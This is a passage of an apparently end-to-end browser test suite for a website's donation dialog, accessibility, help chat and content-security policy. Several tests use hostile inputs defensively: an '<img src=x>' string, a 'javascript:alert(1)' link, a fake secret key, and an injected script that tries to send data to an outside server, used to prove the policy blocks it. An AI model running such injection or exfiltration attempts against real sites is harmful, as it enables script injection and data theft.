    assert.equal(await sees("#yours"), false);
    assert.equal(await run(`${$("#gift button")}.getBoundingClientRect().bottom < innerHeight`), true, "a phone shows the button without scrolling");

    // The name: an empty one and a link don't work.
    await click("#gift button");
    await press("Enter");
    assert.deepEqual([await focus(), await text("#count")], ["nick", "0 of 30"]);
    await press("Enter");
    assert.deepEqual([await text("#wrong"), await run(`${$("#nick")}.ariaInvalid`)], ["Please write a name, or choose “Without a name”.", "true"]);
    await type("Sa");
    assert.deepEqual([await text("#wrong"), await text("#count")], ["", "2 of 30"]);
    await type("ra.com");
    await press("Enter");
    assert.match(await text("#wrong"), /no link/);
    await run(`${$("#nick")}.select()`);
    await type("Sara");
    assert.deepEqual(await run("asked"), []);

    // Closed by accident: the step and the name are still there. A click beside it does nothing.
    await clickAt(5, 5);
    assert.equal(await run(`${$("#pay")}.open`), true, "a click beside the window closed it");
    await press("Escape");
    assert.deepEqual([await run(`${$("#pay")}.open`), await run("document.activeElement.textContent")], [false, "Buy a tea"]);
    await press("Enter");
    assert.deepEqual([await focus(), await run(`${$("#nick")}.value`)], ["nick", "Sara"]);

    // Without internet, or when our bot is busy, there is no exact amount, and the page says so.
    await works(0);
    await press("Enter");
    await until(`${$("#again")}.checkVisibility()`);
    assert.match(await text("#exact"), /^We can't give Sara an exact amount/);
    assert.deepEqual([await sum(), await stored()], ["Send 2.5 USDT", null]);

    // The exact amount
    await works(202);
    await click("#again");
    await until(`${$("#exact")}.textContent.startsWith("The last digits")`);
    assert.deepEqual([await sum(), await text("#sum"), await text("#sum em"), await text(".only"), await sees("#again")], ["Send 2.493172 USDT", "2.493172", "3172", "Only USDT on Solana. The last digits are yours, Sara.", false]);
    assert.deepEqual((await run("asked")).slice(1, 3), [{ name: "Sara", coin: "usdt", network: "solana", dollars: "2.5" }, { ticket: "ticket of Sara solana" }]);
    await click("#much");
    const says = `getComputedStyle(${$("#much b")}).visibility`;
    assert.deepEqual([await run("copied"), await run(`${$("#much")}.ariaLabel`), await run(says), await text("#much b"), await text("#copied"), await text("#copy span")], ["2.493172", "Copy amount", "visible", "Copied", "The amount is copied.", "Copy address"]);
    await click("#copy");
    assert.deepEqual([await text("#copy span"), await run(says)], ["Copied", "hidden"]);
    assert.match(await run("copied"), /^[1-9A-HJ-NP-Za-km-z]{43,44}$/);

    // A browser that doesn't allow it: then the whole address is there to select.
    await run("globalThis.write = navigator.clipboard.writeText, navigator.clipboard.writeText = async () => { throw new Error() }, 0");
    assert.equal(await sees("#whole"), false);
    await click("#copy");
    assert.deepEqual([await sees("#whole"), await text("#copied"), await text("#copy span")], [true, "Your browser didn't allow it. Select it and copy it.", "Copy address"]);
    await run("navigator.clipboard.writeText = write, 0");
    await run(`${$("#whole")}.hidden = true, 0`);

    // "I sent it": the last step says how far the tea is, and never more than we know.
    const way = async () => (await run(`[...document.querySelectorAll("#way li")].map((li) => li.className + ": " + li.innerText.replace("\\n", " / "))`)).map(plain);
    const buttons = () => run(`[...document.querySelectorAll("#after button, #after a")].filter((one) => one.checkVisibility()).map((one) => one.ariaLabel ?? one.textContent)`);
    const LIST = "It's on the list, and on our Discord / Usually within 20 minutes";
    await click("#paid");
    assert.deepEqual([await focus(), await text("#thanked"), await text("#arrived"), (await stored()).paid], ["thanked", "Thank you, Sara!", "Oopsie is waiting for your tea now.", true]);
    assert.deepEqual(await way(), ["ok: You sent it", "now: We look for your payment / An exchange can take some minutes", `: ${LIST}`]);
    assert.deepEqual([await buttons(), await run(`${$("#way .now")}.ariaCurrent`), await run(`${$("#thanked")}.parentElement.role`)], [["Back", "Done", "Open our Discord", "Other amount?"], "step", "status"]);

    // It asks again, also when something is busy, and then stops. A click starts it again.
    await works(503);
    await until("asked.length >= 5");
    await works(202);
    await until(`${$("#retry")}.checkVisibility()`);
    assert.deepEqual([await run("asked.length"), (await way())[1]], [10, ": We look for your payment / It isn't here yet. You can close this page, because we look for it for 3 days."]);
    await click("#retry");
    await until("asked.length === 12");
    assert.deepEqual([(await way())[1].slice(0, 4), await sees("#retry"), await focus(), (await run("asked")).at(-1)], ["now:", false, "ready", { ticket: "ticket of Sara solana" }]);
    // The click was a mistake: the address is still there.
    await click("#address");
    assert.deepEqual([await sees("#copy"), await sum(), (await stored()).paid], [true, "Send 2.493172 USDT", false]);

    // Another network needs another amount.
    assert.equal(await run(`${$('[name="usdt"][value="tron"]')}.click(), getComputedStyle(${$("#send .scan")}).visibility`), "hidden", "the old code stays next to the new network");
    await until(`asked.at(-1).ticket === "ticket of Sara tron"`);
    assert.deepEqual([(await stored()).network, (await stored()).ticket], ["tron", "ticket of Sara tron"]);

    // Nobody sees the page: it waits, and asks right away when somebody comes back.
    const see = (hidden) => run(`Object.defineProperty(document, "hidden", { value: ${hidden}, configurable: true }), document.dispatchEvent(new Event("visibilitychange")), asked.length`);
    const seen = await see(true);
    await new Promise((done) => setTimeout(done, 600));
    assert.equal(await see(false), seen + 1);

    // After a reload, everything is still there, and the box shows it again.
    await ready("/donate/");
    assert.deepEqual([await text("#yours h3"), await text("#yours p")], ["Your tea, Sara", "We look for 2.493172 USDT."]);
    const before = await run("asked.length");
    await click("#yours button");
    assert.deepEqual([await sum(), await text('[data-coin="usdt"] .buy small'), await run("asked.findLast(({ name }) => name).network")], ["Send 2.493172 USDT", "$2.50 in USDT, on Tron", "tron"]);

    // Who sent another amount says which one, and nobody has to pay twice.
    await click("#paid");
    await click("#other");
    assert.deepEqual([await focus(), await text("#unit")], ["real", "USDT"]);
    await type("many");
    await press("Enter");
    assert.deepEqual([await sees("#differs"), await text("#off"), (await stored()).sent], [true, "Please write only a number, like 10.", undefined]);
    await run(`${$("#real")}.select()`);
    await type("٤٫٩٨");
    await press("Enter");
    await until("asked.at(-1).sent");
    assert.deepEqual([await text("#arrived"), await sees("#after"), (await run("asked")).at(-1)], ["We look for 4.98 USDT.", true, { ticket: "ticket of Sara tron", sent: "4.98" }]);
    await ready("/donate/");
    assert.equal(await text("#yours p"), "We look for 4.98 USDT.");
    await click("#yours button");
    assert.deepEqual([await sees("#after"), await text("#arrived")], [true, "We look for 4.98 USDT."]);

    // It was a mistake: the exact amount is still the same.
    await click("#address");
    await until("asked.length && !asked.at(-1).sent");
    assert.deepEqual([await sees("#copy"), await sum(), (await run("asked")).at(-1)], [true, "Send 2.493172 USDT", { ticket: "ticket of Sara tron" }]);

    // It arrives while the address is still there. The name isn't on the list yet, so nothing says that.
    await works(200);
    await until(`${$("#after")}.checkVisibility()`);
    assert.ok(await run("asked.length") > before);
    assert.deepEqual([await text("#thanked"), await text("#arrived"), await focus(), await stored()], ["Your tea is here!", "Thank you! It's on the list in a moment.", "thanked", null]);
    assert.deepEqual([await way(), await buttons()], [["ok: You sent it", "ok: We found your payment", "ok: It's on its way to the list / We look at the name before it's there and on our Discord."], ["Show me the list", "See it on Discord"]]);
    assert.equal(await run(`${$("#scene")}.classList.contains("happy")`), true);
    const tea = (change) => run(`globalThis.teas = [${JSON.stringify({ id: "1".repeat(87), coin: "usdt", network: "tron", amount: "2.493172", time: Math.floor(Date.now() / 1000), name: "Sara", ...change })}], 0`);
    for (const other of [{ name: undefined }, { name: "Tom" }, { amount: "2.49" }, { network: "solana" }, { time: 1_700_000_000 }]) {
      await tea(other);
      await until(`document.querySelectorAll("#teas li").length === 1`);
      await new Promise((done) => setTimeout(done, 250));
      assert.equal(await text("#arrived"), "Thank you! It's on the list in a moment.", JSON.stringify(other));
    }
    await tea({});
    await until(`${$("#arrived")}.textContent === "Thank you! Your name is on the list now."`);
    assert.equal((await way())[2], "ok: It's on the list, and on our Discord");
    await click("#ready");
    assert.deepEqual([await run(`${$("#pay")}.open`), await sees("#yours"), await focus(), await text("#teas b")], [false, false, "thanks", "Sara"]);

    // Another tea starts at the first step. It arrives when the window is closed, and isn't exact.
    await works(202);
    await click("#gift button");
    assert.equal(await sees("#method"), true);
    await press("Enter");
    await run(`${$("#nick")}.select()`);
    await type("هێمن");
    await press("Enter");
    await until(`${$("#exact")}.textContent.startsWith("The last digits")`);
    await click("#paid");
    assert.equal(await text("#thanked"), "Thank you, هێمن!");
    await click("#ready");
    assert.deepEqual([await run(`${$("#pay")}.open`), await text("#yours h3"), await sees("#yours button")], [false, "Your tea, هێمن", true]);
    await works(201);
    await until(`${$("#yours h3")}.textContent === "Your tea is here!"`);
    assert.deepEqual([await text("#yours p"), await sees("#yours button")], ["Thank you! It's on the list in a moment.", false]);

    // Without a name, nothing goes to our bot.
    await ready("/donate/");
    const quiet = await run("asked.length");
    await click("#gift button");
    await press("Enter");
    await click("#without");
    await new Promise((done) => setTimeout(done, 300));
    assert.deepEqual([await sum(), await sees("#much"), await run("asked.length")], ["Send 2.5 USDT", true, quiet]);
    await click("#paid");
    assert.deepEqual([await text("#thanked"), await text("#arrived"), await way(), await buttons(), await focus()], ["Thank you!", "You don't need this page any more.",
      ["ok: You sent it", ": We look for your payment / Without an exact amount, this page can't see it.", ": It's on the list, and on our Discord / Usually within some hours"], ["Back", "Done", "Open our Discord"], "thanked"]);
    await click("#ready");
    assert.deepEqual([await sees("#yours"), await run("asked.length")], [false, quiet]);
    // And when our bot didn't have an exact amount, we don't know the name.
    await works(503);
    await click("#gift button");
    assert.equal(await sees("#method"), true, "the next tea starts at the first step");
    await press("Enter");
    await type("Sara");
    await press("Enter");
    await until(`${$("#again")}.checkVisibility()`);
    await click("#paid");
    assert.match(await text("#arrived"), /^We don't know yet that this tea is from Sara\. Tell us on Discord/);
    const asks = await run("asked.length");

    // After 3 days, or when our bot says so, it is forgotten.
    const old = (days) => run(`localStorage.setItem("tea", JSON.stringify({ name: "Old", coin: "usdc", network: "base", dollars: "3", amount: "2.993172", ticket: "x", since: Math.floor(Date.now() / 1000) - ${days} * 86400 }))`);
    await old(4);
    await ready("/donate/");
    assert.deepEqual([await sees("#yours"), await stored(), await run("asked.length")], [false, null, asks]);
    await old(1);
    await works(410);
    await ready("/donate/");
    await until(`asked.length === ${asks + 1} && !${$("#yours")}.checkVisibility()`);
    assert.deepEqual([await stored(), await run('document.querySelector("[name=coin]:checked").value')], [null, "usdc"]);

    // Every step fits on each phone, and its buttons are large enough for a finger. The last one can scroll
    // on a short screen, but not to the code, the amount and the button. Oopsie's hands are never over them.
    await works(202);
    for (const path of ["/donate/", "/ckb/donate/", "/ar/donate/", "/ku/donate/", "/pt-br/donate/", "/tr/donate/"]) {
      for (const [width, height] of [[320, 568], [360, 640], [390, 664], [390, 844], [1366, 800]]) {
        await size(width, height);
        await run("localStorage.clear()");
        await ready(path);
        // The card of the page: each box is large enough for a finger, and no text is wider than its place.
        assert.deepEqual(await run(`(() => {
          const all = [...document.querySelectorAll("#gift label:has(input[type=radio]), #gift button, #gift summary")], box = (el) => el.getBoundingClientRect(), card = box(${$("#gift")});
          const title = document.createRange(), own = box(${$("#own summary")});
          title.selectNodeContents(${$("#how")});
          const words = box(title);
          return { small: all.filter((el) => box(el).height < 44 || box(el).width < 44).length, out: all.filter((el) => box(el).left < card.left || box(el).right > card.right || el.scrollWidth > el.clientWidth + 1).length,
            meet: words.left < own.right && words.right > own.left && words.top < own.bottom && words.bottom > own.top, wide: document.documentElement.scrollWidth > innerWidth };
        })()`), { small: 0, out: 0, meet: false, wide: false }, `${path} ${width} the card`);
        await click("#gift button");
        for (const step of ["#method", "#ask", "#send", "#after"]) {
          await until(`${$(step)}.checkVisibility() && !${$("#send")}.classList.contains("busy")`);
          const seen = await run(`(() => {
            const window = ${$("#pay")}.getBoundingClientRect(), all = [...document.querySelectorAll("#pay button, #pay .field input, #pay summary, #pay a, #pay .coins label")].filter((el) => el.checkVisibility());
            const roll = ${$("#roll")}, box = (el) => el.getBoundingClientRect(), hands = [...document.querySelectorAll(".holder i")].map(box);
            const meet = (a, b) => a.top < b.bottom && a.bottom > b.top;
            const main = [...document.querySelectorAll(${step === "#send" ? '"#send .qr, #send .buy, #sum, #much, #copy, #paid"' : '"#pay h2, #pay form button:not(.corner), #ready"'})].filter((el) => el.checkVisibility()).map(box);
            return { inside: window.left >= 0 && window.right <= innerWidth && window.top >= 0 && window.bottom <= innerHeight, scrolls: (${!["#send", "#after"].includes(step)} || innerHeight > 700) && roll.scrollHeight > roll.clientHeight,
              hidden: main.filter((one) => one.top < box(roll).top || one.bottom > box(roll).bottom).length + (${step === "#send"} && meet(box(${$("#copy")}), box(${$("#paid")})) ? 1 : 0), held: hands.length === 6 && !hands.some((hand) => main.some((one) => one.top < hand.bottom && one.left < hand.right && one.right > hand.left)),
              sideways: roll.scrollWidth > roll.clientWidth, wide: document.documentElement.scrollWidth > innerWidth, small: all.filter((el) => el.offsetHeight < 44 || el.offsetWidth < 44).map((el) => el.outerHTML) };
          })()`);
          assert.deepEqual(seen, { inside: true, scrolls: false, hidden: 0, held: true, sideways: false, wide: false, small: [] }, `${path} ${width} ${step}`);
          if (step === "#send") {
            // The whole address is the only one, and stays there for another network.
            await run(`${$("#whole")}.hidden = false, 0`);
            await run(`${$('[name="usdt"][value="bnb"]')}.click()`);
            await until(`!${$("#send")}.classList.contains("busy")`);
            assert.deepEqual(await run(`(() => {
              const seen = [...document.querySelectorAll("#whole code")].filter((el) => el.checkVisibility());
              const way = (el) => getComputedStyle(el).direction;
              return [seen.length, seen[0].dataset.address, way(seen[0]), way(${$(".sum")}), ${$("#roll")}.scrollWidth > ${$("#roll")}.clientWidth];
            })()`), [1, "ethereum", "ltr", "ltr", false], `${path} ${width}`);
            // The list of the networks: all boxes are the same, and nothing touches the edge of the window.
            await run(`${$('[data-coin="usdt"] summary')}.click()`);
            const list = await run(`(() => {
              const roll = ${$("#roll")}, sheet = ${$(".sheet")}.getBoundingClientRect(), boxes = [...document.querySelectorAll('[data-coin="usdt"] label')];
              roll.scrollTop = roll.scrollHeight;
              const all = boxes.map((el) => el.getBoundingClientRect());
              const names = [...document.querySelectorAll('[data-coin="usdt"] label small span')].filter((el) => el.getClientRects().length !== 1);
              return { high: new Set(all.map((box) => Math.round(box.height))).size, broken: names.length, gap: Math.round(sheet.bottom - Math.max(...all.map((box) => box.bottom)) - (Math.min(...all.map((box) => box.left)) - sheet.left)) };
            })()`);
            assert.deepEqual([list.high, list.broken, list.gap >= 0 && list.gap <= 2], [1, 0, true], `${path} ${width} ${JSON.stringify(list)}`);
            // Only the buttons have a frame for the keyboard, and not the whole window.
            assert.deepEqual(await run(`[${$("#pay")}, ${$("#back")}].map((el) => { el.focus(); return [document.activeElement === el, getComputedStyle(el).outlineStyle]; })`), [[true, "none"], [true, "solid"]]);
          }
          if (step === "#ask") await type("Sara");
          if (step === "#send") {
            await run(`${$('[name="usdt"][value="solana"]')}.click(), ${$("#paid")}.click()`);
            await run(`${$("#roll")}.scrollTop = 0`);
          } else if (step !== "#after") await press("Enter");
        }
      }
    }
  });
});

test("Oopsie holds the card, and nothing on donate/ covers something else", { skip }, async () => {
  await drive("/donate/", (name, data) => data, async ({ run, until, size, go, still, press }) => {
    await still();
    for (const [width, height] of [[320, 568], [390, 844], [1440, 900]]) {
      for (const path of ["/donate/", "/ckb/donate/"]) {
        await size(width, height);
        await go(path);
        await until(`location.pathname === "${path}" && document.readyState === "complete" && document.fonts.status === "loaded"`);
        await run(`document.querySelector('[name="teas"]').focus()`);
        await press("Tab", 8); // back and in again with the keyboard, for its outline
        await press("Tab");
        assert.deepEqual(await run(`(() => {
          const box = (el) => el.getBoundingClientRect(), tea = document.querySelector('[name="teas"]:checked').parentElement;
          const meet = (a, b) => a.left < b.right && a.right > b.left && a.top < b.bottom && a.bottom > b.top;
          const hands = [...document.querySelectorAll(".scene .hands i")].map(box), frame = box(document.querySelector(".scene .oopsie"));
          const { outlineStyle, outlineWidth, outlineOffset } = getComputedStyle(tea), gap = parseFloat(outlineOffset), more = gap + parseFloat(outlineWidth), { left, right, top, bottom } = box(tea);
          const inside = [...tea.querySelectorAll("svg, small")].map(box);
          return {
            hands: hands.length, seen: hands.every((hand) => hand.left >= 0 && hand.right <= innerWidth),
            sides: hands.filter((hand) => hand.left < frame.left).length, outline: outlineStyle,
            around: inside.every((one) => one.left >= left - gap && one.right <= right + gap && one.top - 6 >= top - gap && one.bottom <= bottom + gap),
            free: !hands.some((hand) => meet(hand, { left: left - more, right: right + more, top: top - more, bottom: bottom + more })) && bottom + more <= box(document.querySelector("#gift button")).top,
            moves: document.getAnimations().length,
          };
        })()`), { hands: 6, seen: true, sides: 3, outline: "solid", around: true, free: true, moves: 0 }, `${path} ${width}`);
      }
    }
  });
});

test("donate/ works in a browser that keeps nothing, and only reaches our bot", { skip }, async () => {
  const seen = await visit("/donate/", (name, data) => {
    if (name === "/tea.js") {
      return data.replace("const BOT", `Object.defineProperty(globalThis, "localStorage", { get() { throw new Error("not allowed"); } });
        const blocked = [];
        document.addEventListener("securitypolicyviolation", ({ blockedURI }) => blocked.push(blockedURI));
        globalThis.blocked = blocked;\nconst BOT`);
    }
    return name !== "/donate.js" ? data : `${data}
      const wait = () => new Promise((done) => setTimeout(done, 50));
      form.querySelector("button").click();
      method.requestSubmit();
      nick.value = "Sara";
      ask.requestSubmit(); // the real address, but this Chrome can't reach it
      while (again.hidden) await wait();
      for (const path of ["tea/look", "teas"]) await fetch("https://mcp.oopsdex.com/" + path).catch(() => {});
      const names = [...blocked];
      await fetch("https://mcp.oopsdex.com/other").catch(() => {});
      await fetch("https://example.com/").catch(() => {});
      await wait();
      await fetch("/told", { method: "POST", body: JSON.stringify({ title: sum.ariaLabel, names, others: blocked.length }) });`;
  });
  assert.deepEqual(seen, { title: "Send 2.5 USDT", names: [], others: 2 }, "the rule of the page allows only the addresses for the names");
});

// axe-core knows the rules for people who use a keyboard or a screen reader, or who can't see
// well: https://github.com/dequelabs/axe-core. It can't find everything, so also try a new page
// yourself, with only the Tab key.
const PAGES = {
  "/": "true", "/errors/": "true", "/security/": "true", "/errors/php/laravel/missing-app-key/": "true", "/updates/laravel-13/": "true", "/updates/tailwind-4/": "true",
  "/malware/": "true", "/malware/stealer/": "true", "/malware/package/": "true", "/malware/remote/asyncrat/": "true", "/malware/wacatac/": "true", "/malware/stealer/lumma-stealer/": "true", "/guides/": "true", "/guides/debian/firewall/": "true",
  "/security/js/node/sql-injection/": "true", "/news/": "true", "/install/": "true", "/contribute/": "true", "/donate/": "true", "/privacy/": "true", "/help/": "true", "/oopsie/": "true", "/oopsie/?window": "true", "/404.html": "true",
  "/check/?example": 'document.querySelector("#top.done")', // wait until the example is there
  "/share/?example": '!document.getElementById("fixes").hidden',
  // With the first error of a long log
  "/?example": '(text.value || (text.value = "ok\\n".repeat(50) + "TypeError: x is not a function\\n", text.dispatchEvent(new Event("input")))) && document.querySelector(".lines .main")',
  // With the window, at the name and at the address
  "/ckb/donate/": 'document.getElementById("pay").open || document.querySelector("#gift button").click(), true',
  "/ar/donate/": '(document.getElementById("pay").open || document.querySelector("#gift button").click(), document.getElementById("send").checkVisibility() || (document.querySelector("#method button").click(), document.getElementById("without").click()), true)',
  // With the step after "I sent it"
  "/tr/donate/": '(document.getElementById("pay").open || document.querySelector("#gift button").click(), document.getElementById("after").checkVisibility() || (document.querySelector("#method button").click(), document.getElementById("without").click(), document.getElementById("paid").click()), true)',
  // From right to left, and with a menu for the languages
  "/ar/": "true", "/ar/errors/": "true", "/ar/check/?example": 'document.querySelector("#top.done")',
};
test("everybody can use the pages", { skip, concurrency: 3 }, async (t) => {
  const axe = readFileSync(createRequire(import.meta.url).resolve("axe-core/axe.min.js"), "utf8").replaceAll("</script", "<\\/script");
  const look = async (page, ready, dark) => {
    const script = `
      const wait = () => new Promise((done) => setTimeout(done, 100));
      while (!(${ready})) await wait();
      for (const more of document.querySelectorAll("details")) more.open = true;
      await document.fonts.ready;
      await wait();
      const { violations } = await axe.run(document, { resultTypes: ["violations"] });
      const problems = violations.filter(({ impact }) => impact === "serious" || impact === "critical")
        .map(({ id, help, nodes }) => ({ id, help, places: nodes.map((node) => node.html.slice(0, 200) + ": " + node.failureSummary) }));
      await fetch("/told", { method: "POST", body: JSON.stringify({ problems, dark: matchMedia("(prefers-color-scheme: dark)").matches }) });`;
    const seen = await visit(page, (name, data) => (name !== page.split("?")[0] ? data : data
      .replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, "")
      .replaceAll('"https://oopsdex.com/', '"/') // the page for wrong addresses has full links, also to its style
      .replace("</body>", () => `<script>${axe}</script><script type="module">${script}</script></body>`)),
    [`--blink-settings=preferredColorScheme=${dark ? 0 : 1}`]);
    assert.deepEqual(seen, { problems: [], dark });
  };
  await Promise.all(Object.entries(PAGES).flatMap(([page, ready]) =>
    [false, true].map((dark) => t.test(`${page} ${dark ? "dark" : "light"}`, () => look(page, ready, dark)))));
});

test("the chat answers in the browser, and sends only what the handbook doesn't know", { skip }, async () => {
  const seen = await visit("/oopsie/", (name, data) => (name !== "/oopsie.js" ? data : `${data}
    const real = fetch, sent = [], steps = [];
    globalThis.fetch = async (to, how) => {
      if (!String(to).startsWith("https://")) return real(to, how);
      sent.push([String(to), how.body]);
      if (String(to).endsWith("/mail")) return new Response("", { status: sent.length > 2 ? 200 : 503 });
      return Response.json({ answer: "Turn it.\\n1. One\\n2. Two\\n<img src=x>" });
    };
    // An answer can be more than one message, so this is everything after the last question.
    const last = () => { const all = [...chat.children], box = document.createElement("div"); box.append(...all.slice(all.findLastIndex((one) => one.matches(".mine")) + 1).map((one) => one.cloneNode(true))); return { innerText: [...box.children].map((one) => one.textContent).join(" "), querySelectorAll: (what) => box.querySelectorAll(what) }; };
    const say = async (text) => { await ask(text); steps.push({ text: last().innerText, sent: sent.length, pictures: last().querySelectorAll("img:not(.avatar)").length, items: last().querySelectorAll("li").length, links: [...last().querySelectorAll("a")].map((a) => new URL(a.href).pathname) }); };
    (async () => {
      await say("somebody stole my password");
      await say("npm error code ERESOLVE");
      await say("my screen is upside down, and my key is sk_live_0123456789abcdefghij");
      await ask("I want to talk to a real person");
      [...chat.querySelectorAll("button")].filter((b) => b.textContent === "Write to support").at(-1).click();
      const letter = document.getElementById("letter");
      letter.querySelector("input").value = "sara@example.com";
      letter.querySelector("textarea").value = "It is red & blue, password: abc";
      const send = async () => { letter.requestSubmit(); await new Promise((done) => setTimeout(done, 200)); };
      await send();
      const failed = { text: letter.innerText, link: letter.querySelector("a")?.href, kept: letter.querySelector("textarea").value };
      await send();
      await real("/told", { method: "POST", body: JSON.stringify({ steps, sent, failed, end: last().innerText }) });
    })();`));
  const [password, error, screen] = seen.steps;
  assert.match(password.text, /Change this password now/);
  assert.deepEqual([password.sent, password.links], [0, ["/guides/opened/password/"]]);
  assert.match(error.text, /I know this error/);
  assert.ok(error.sent === 0 && error.links[0].startsWith("/errors/"), "an error stays in the browser");
  assert.match(screen.text, /<img src=x>[^]*An AI wrote this, so it can be wrong\./);
  assert.deepEqual([screen.sent, screen.pictures, screen.items], [1, 0, 2]);
  const [[to, body], [mailTo, mail]] = seen.sent;
  assert.deepEqual([to, mailTo], ["https://mcp.oopsdex.com/ask", "https://mcp.oopsdex.com/mail"]);
  assert.ok(!body.includes("sk_live") && JSON.parse(body).question.includes("[hidden]"));
  assert.equal(JSON.parse(body).before.length, 2);
  assert.deepEqual(JSON.parse(mail), { email: "sara@example.com", text: "It is red & blue, password: [hidden]", about: "the website" });
  assert.match(seen.failed.text, /can't send it right now/);
  assert.match(seen.failed.link, /^mailto:support@oopsdex\.com\?subject=A%20question&body=It%20is%20red%20%26%20blue/);
  assert.match(seen.failed.kept, /^It is red/);
  assert.match(seen.end, /Sent\. A real person reads it/);
});

test("the chat opens in a small window, and stays there after a reload and on the next page", { skip }, async () => {
  await drive("/errors/", (name, data) => data, async ({ run, until, size, go, click, press, type }) => {
    const inside = (what) => `document.querySelector(".chatbox iframe")?.contentDocument?.${what}`;
    const state = () => run(`({ path: location.pathname, open: document.querySelector(".chatbox")?.checkVisibility() ?? false, button: document.querySelector(".ask").checkVisibility() })`);
    await size(1280, 800);
    await go("/errors/");
    await until(`document.readyState === "complete" && document.querySelector(".ask")`);
    await click(".ask");
    await until(inside(`activeElement?.id === "question"`)); // somebody can type at once
    assert.deepEqual(await state(), { path: "/errors/", open: true, button: false });
    const seen = await run(`(() => {
      const frame = document.querySelector(".chatbox iframe"), box = document.querySelector(".chatbox").getBoundingClientRect(), doc = frame.contentDocument, field = doc.getElementById("question").getBoundingClientRect();
      return { inSight: box.left >= 0 && box.top >= 0 && box.right <= innerWidth && box.bottom <= innerHeight, field: field.top > 0 && field.bottom < frame.clientHeight,
        only: ["header", "footer", ".top", "aside"].filter((name) => doc.querySelector(name).checkVisibility()), wide: doc.documentElement.scrollWidth > frame.clientWidth, says: doc.querySelector(".sent").checkVisibility() };
    })()`);
    assert.deepEqual(seen, { inSight: true, field: true, only: [], wide: false, says: true });
    await type("somebody stole my password");
    await press("Enter");
    await until(inside(`getElementById("chat").textContent.includes("Change this password now")`));
    assert.equal(await run(inside(`querySelector(".picks a").closest("html").querySelector("base").target`)), "_blank", "a link doesn't take the chat away");
    await press("Escape");
    await until(`document.activeElement === document.querySelector(".ask")`);
    assert.deepEqual(await state(), { path: "/errors/", open: false, button: true });
    await press("Enter");
    await until(inside(`activeElement?.id === "question"`));
    assert.ok(await run(inside(`getElementById("chat").textContent.includes("Change this password now")`)), "the chat is still there");
    // It is open, so it is there again after a reload and on the next page, with everything that both said. The keyboard stays in the page.
    const back = inside(`getElementById("chat")?.textContent.includes("Change this password now")`);
    const fresh = (path) => until(`!globalThis.old && document.readyState === "complete" && location.pathname === "${path}"`);
    await run(`globalThis.old = true, setTimeout(() => location.reload()), 0`);
    await fresh("/errors/");
    await until(back);
    assert.deepEqual(await state(), { path: "/errors/", open: true, button: false });
    assert.notEqual(await run(`document.activeElement.tagName`), "IFRAME");
    await go("/security/");
    await fresh("/security/");
    await until(back);
    await click(".chatbox button");
    assert.equal((await state()).open, false);
    await go("/errors/");
    await fresh("/errors/");
    assert.equal((await state()).open, false, "somebody closed it");

    // On a phone, it comes up from the bottom, and the page behind it is dark.
    await size(390, 800);
    await click(".ask");
    await until(back);
    await until(`document.querySelector(".chatbox").getAnimations().length === 0`);
    const phone = await run(`(() => { const box = document.querySelector(".chatbox").getBoundingClientRect(); return { left: box.left, right: innerWidth - box.right, bottom: innerHeight - box.bottom, top: box.top > 20, shade: document.querySelector(".chatshade").checkVisibility() }; })()`);
    assert.deepEqual(phone, { left: 0, right: 0, bottom: 0, top: true, shade: true });
    await go("/security/");
    await fresh("/security/");
    assert.equal((await state()).open, false, "it doesn't cover a page that somebody has just chosen");
    await run(`document.querySelector(".ask").click()`);
    await until(back);
    await run(`document.querySelector(".chatshade").click()`);
    assert.equal((await state()).open, false);
  });
});

test("the browser keeps the chat for a day, and somebody can delete it", { skip }, async () => {
  await drive("/oopsie/", (name, data) => data, async ({ run, until, go, click, type, press }) => {
    const says = (text) => `document.getElementById("chat")?.textContent.includes(${JSON.stringify(text)})`;
    const again = async () => {
      await run(`globalThis.old = true, setTimeout(() => location.reload()), 0`);
      await until(`!globalThis.old && document.readyState === "complete" && document.getElementById("forget")`);
    };
    await go("/oopsie/");
    await until(`document.readyState === "complete" && document.getElementById("question")`);
    assert.equal(await run(`document.getElementById("forget").checkVisibility()`), false);
    await click("#question");
    await type("somebody stole my password");
    await press("Enter");
    await until(says("Change this password now"));
    await again();
    await until(says("Change this password now"));
    assert.equal(await run(`[...document.querySelectorAll("#chat .picks a")].map((a) => new URL(a.href).pathname).join()`), "/guides/opened/password/", "the buttons work again");

    // What is saved is only a text, also if somebody changed it. Without an answer, the page offers to ask again.
    await run(`(() => { const kept = JSON.parse(localStorage.oopsie); kept.lines.push({ text: "<img src=x>", picks: [{ title: "Bad", page: "javascript:alert(1)" }] }, { mine: "hello" }); localStorage.oopsie = JSON.stringify(kept); })()`);
    await again();
    await until(says("<img src=x>"));
    assert.equal(await run(`document.querySelectorAll("#chat img:not(.avatar)").length`), 0);
    assert.ok(await run(`[...document.querySelectorAll("#chat a")].every((a) => a.href.startsWith(location.origin + "/"))`), "a link only leads to our website");
    await run(`[...document.querySelectorAll("#chat button")].find((b) => b.textContent === "Ask me again").click()`);
    await until(`!${says("The page closed")} && !document.querySelector(".typing")`);
    assert.equal(await run(`[...document.querySelectorAll(".mine")].filter((one) => one.textContent === "You: hello").length`), 1);

    await click("#forget");
    assert.deepEqual(await run(`[localStorage.oopsie ?? null, document.querySelectorAll("#chat .line").length]`), [null, 1]);
    await again();
    assert.equal(await run(says("Change this password now")), false);

    // After a day, every page of the website deletes it.
    await run(`localStorage.oopsie = JSON.stringify({ until: Date.now() - 1, lines: [{ text: "An old one." }], before: [] })`);
    await go("/errors/");
    await until(`location.pathname === "/errors/" && document.readyState === "complete" && localStorage.oopsie === undefined`);
  });
});

test("nothing can be sent to another website", { skip }, async () => {
  let got = [];
  const other = await listen((request, response) => {
    got.push(request.url.slice(1));
    response.setHeader("Access-Control-Allow-Origin", "*");
    response.setHeader("Content-Type", "text/javascript");
    response.end();
  });
  // share/ and the start page use the same worker. People trust them with their logs.
  // The search box of every page says that nothing is sent, so the start page is here too.
  const attack = (page, script, policy) => visit(page, (name, data) => {
    if (name === "/check/worker.js") return `(async () => { ${escape("worker", other.address)} postMessage({ ready: true }); })();`;
    if (name === script) return `${data}\n (async () => { ${page === "/" ? `const { ready } = (await import("./check/program.js")).startProgram(""); await ready;` : "await ready;"} ${escape("page", other.address)} fetch("/told", { method: "POST", body: "{}" }); })();`;
    if (name === page) return policy ? data : withoutPolicy(data);
    return data;
  });
  try {
    for (const [page, script] of [["/check/", "/check/report.js"], ["/share/", "/check/share.js"], ["/", "/page.js"]]) {
      got = [];
      await attack(page, script, true);
      assert.deepEqual(got, [], page);

      // Without the policy, all of them get out. Otherwise this test would prove nothing.
